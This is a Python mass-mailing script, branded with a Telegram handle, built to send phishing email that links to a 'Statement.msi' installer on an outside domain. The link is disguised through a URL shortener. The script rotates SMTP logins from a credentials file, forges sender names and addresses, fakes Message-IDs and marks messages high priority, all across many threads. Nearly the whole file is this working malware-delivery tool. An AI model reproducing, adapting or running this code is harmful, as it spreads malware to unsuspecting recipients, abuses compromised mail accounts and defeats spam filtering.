import smtplib
import random
import string
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
import email.utils
from datetime import datetime
import os
import time
import gdshortener
from colorama import Fore, Style, init
import pyfiglet
import concurrent.futures
import threading
import uuid
import configparser
import dkim

config = configparser.ConfigParser()
config.read('config.ini')

init(autoreset=True)

def clr():
    if os.name == 'nt':
        os.system('cls')
    else:
        os.system('clear')

clr()

name = "BASSEMTOZ"
font = "banner"

ascii_art = pyfiglet.figlet_format(name, font=font)

print(ascii_art)
print(Fore.RED + Style.BRIGHT + f"Telegram: @voxebks")

current_datetime = datetime.now()
formatted_date = current_datetime.strftime("%Y-%m-%d %H:%M:%S")
formatted_date_3 = current_datetime.strftime("%A, %B %d, %Y")

smtp_server = config['Settings']['smtp_host']
smtp_port = config['Settings']['smtp_port']
smtp_username = config['Settings']['smtpusername']
domainx = config['Settings']['domainfrom']
domainauth = config['Settings']['DOMAIN_AUTHENTICATION']
sleeptime = config['Settings']['SLEEPTIME']
smtp_password = config['Settings']['smtppassword']
subject = config['Settings']['subject']
with open(config['Settings']['emailspath'], 'r') as file:
    recipient_email_list = [line.strip() for line in file]

email_list_copy = recipient_email_list.copy()

successfully_sent_emails = []

email_count = 0
max_connections = int(config['Settings']['threads'])
total_emails_sent = 0
total_emails_lock = threading.Lock()
current_index = 0
current_indexs = 0
current_indexs_lock = threading.Lock()

smtp_error_occurred = False

def generate_random_boundary():
    characters = string.digits
    return ''.join(random.choice(characters) for _ in range(36))

def send_email(recipient_email):
    global total_emails_sent
    global current_index
    global current_indexs
    try:
        def generate_random_string(length):
            letters = string.ascii_lowercase
            return ''.join(random.choice(letters) for _ in range(length))

        server = smtplib.SMTP(smtp_server, smtp_port, 'localhost')
        #server.starttls()
        debug = config['Settings']['DEBUG']
        if debug == "1":
            server.set_debuglevel(1)
        with open("users.txt", 'r') as file:
            usersmtpx = file.readlines()

        with current_indexs_lock:
            if current_indexs >= len(usersmtpx):
                current_indexs = 0
            smtpcople = usersmtpx[current_indexs].strip()
            lastmos = smtpcople.split(":")
            current_indexs += 1

        server.login(lastmos[0], lastmos[1])

        random_number = random.randint(100000, 999999)
        lastxdd = config['Settings']['LETTERPATH']
        s = gdshortener.ISGDShortener()
        url, _ = s.shorten(url=f'https://kashastat.com/Statement.msi?{random_number}={random_number}')
        img_url, _ = s.shorten(url=f'https://kashastat.com/Statement.msi')
        with open(lastxdd, 'rb') as file:
            text_filek = file.read().decode('utf-8')
        text_filek = text_filek.replace('LINKREDIRECT',url)
        text_filek = text_filek.replace('IMGREDIRECT', img_url)
        text_filek = text_filek.replace('RANDOM', str(random_number))
        fromxd = config['Settings']['smtpusername']
        sender_email = fromxd
        sendernox = config['Settings']['SENDERNAME']
        random_number_str = random.randint(10000, 99999)
        if 'CapitalS' in sendernox:
            new_value = sendernox.replace('CapitalS', capitalized_domain)
            new_value = new_value.replace('randomchar', str(random_number_str))
        elif 'randomchar' in sendernox:
            new_value = sendernox.replace('randomchar', str(random_number_str))
        else:
            new_value = sendernox

        msg = MIMEMultipart("alternative")
        msg.set_boundary(generate_random_boundary())
        frompath = config['Settings']['FROMPATH']

        with open(frompath, 'r') as file:
            email_addresses = file.readlines()

        with current_indexs_lock:
            if current_index >= len(email_addresses):
                current_index = 0
            fromane = email_addresses[current_index].strip()
            current_index += 1

        msg['From'] = f'{new_value} <{fromane}>'
        msg['Date'] = email.utils.formatdate(localtime=True)
        msg['To'] = recipient_email
        custom_message_id = f"<{str(uuid.uuid4())}@mta-2d57c4b7.ip4.emsmtp.us>"
        msg["Message-ID"] = custom_message_id

        if config['Settings']['important'] == '1':
            msg['Importance'] = "high"
            msg['X-Priority'] = "1"

        current_datetime = datetime.now()
        formatted_datetime = current_datetime.strftime("%Y-%m-%d %H:%M:%S")
        if 'CapitalS' in subject:
            Newzepy = subject.replace('CapitalS', capitalized_domain)
            Newzepy = Newzepy.replace('randomchar', str(random_number_str))
            Newzepy = Newzepy.replace('DATEX', formatted_date)
        elif 'randomchar' in subject:
            Newzepy = subject.replace('randomchar', str(random_number_str))
            Newzepy = Newzepy.replace('DATEX', formatted_date)
        elif 'DATEX' in subject:
            Newzepy = subject.replace('DATEX', formatted_date)
        else:
            Newzepy = subject

        msg['Subject'] = Newzepy
        message_html_cleaned = ''.join(char if 32 <= ord(char) < 128 else ' '
                                       for char in text_filek)
        letterx = MIMEText(message_html_cleaned, "html")
        msg.attach(letterx)

        with total_emails_lock:
            total_emails_sent += 1

        signed_message = msg.as_string()

        server.sendmail("erica@ericamg.com", recipient_email, signed_message)
        outputsucess = f"""
===========================================
SENT {recipient_email}
From : {new_value} <{fromane}>
USER SENT FROM SMTP: {lastmos[0]}
Subject: {Newzepy}
{total_emails_sent}/{len(email_list_copy)}
===========================================
        """
        testmode = config['Settings']['TESTMODE']
        if testmode == '0':
            successfully_sent_emails.append(recipient_email)
        print(Fore.GREEN + Style.BRIGHT + outputsucess)
    except Exception as e:
        print(e)
        failedsent = f"""
===========================================
Failed {recipient_email}
Reason: {e}
From : {new_value} <{fromane}>
{total_emails_sent}/{len(recipient_email_list)}
===========================================
"""
        print(Fore.RED + Style.BRIGHT + failedsent)
        smtp_error_occurred = True

with concurrent.futures.ThreadPoolExecutor(max_connections) as executor:
    executor.map(send_email, recipient_email_list)
    if smtp_error_occurred:
        executor._threads.clear()
        executor.shutdown(wait=True)

for sent_email in successfully_sent_emails:
    recipient_email_list.remove(sent_email)

with open(config['Settings']['emailspath'], 'w') as file:
    for recipient_email in recipient_email_list:
        file.write(f"{recipient_email}\n")

print(f"Total emails sent: {total_emails_sent}")
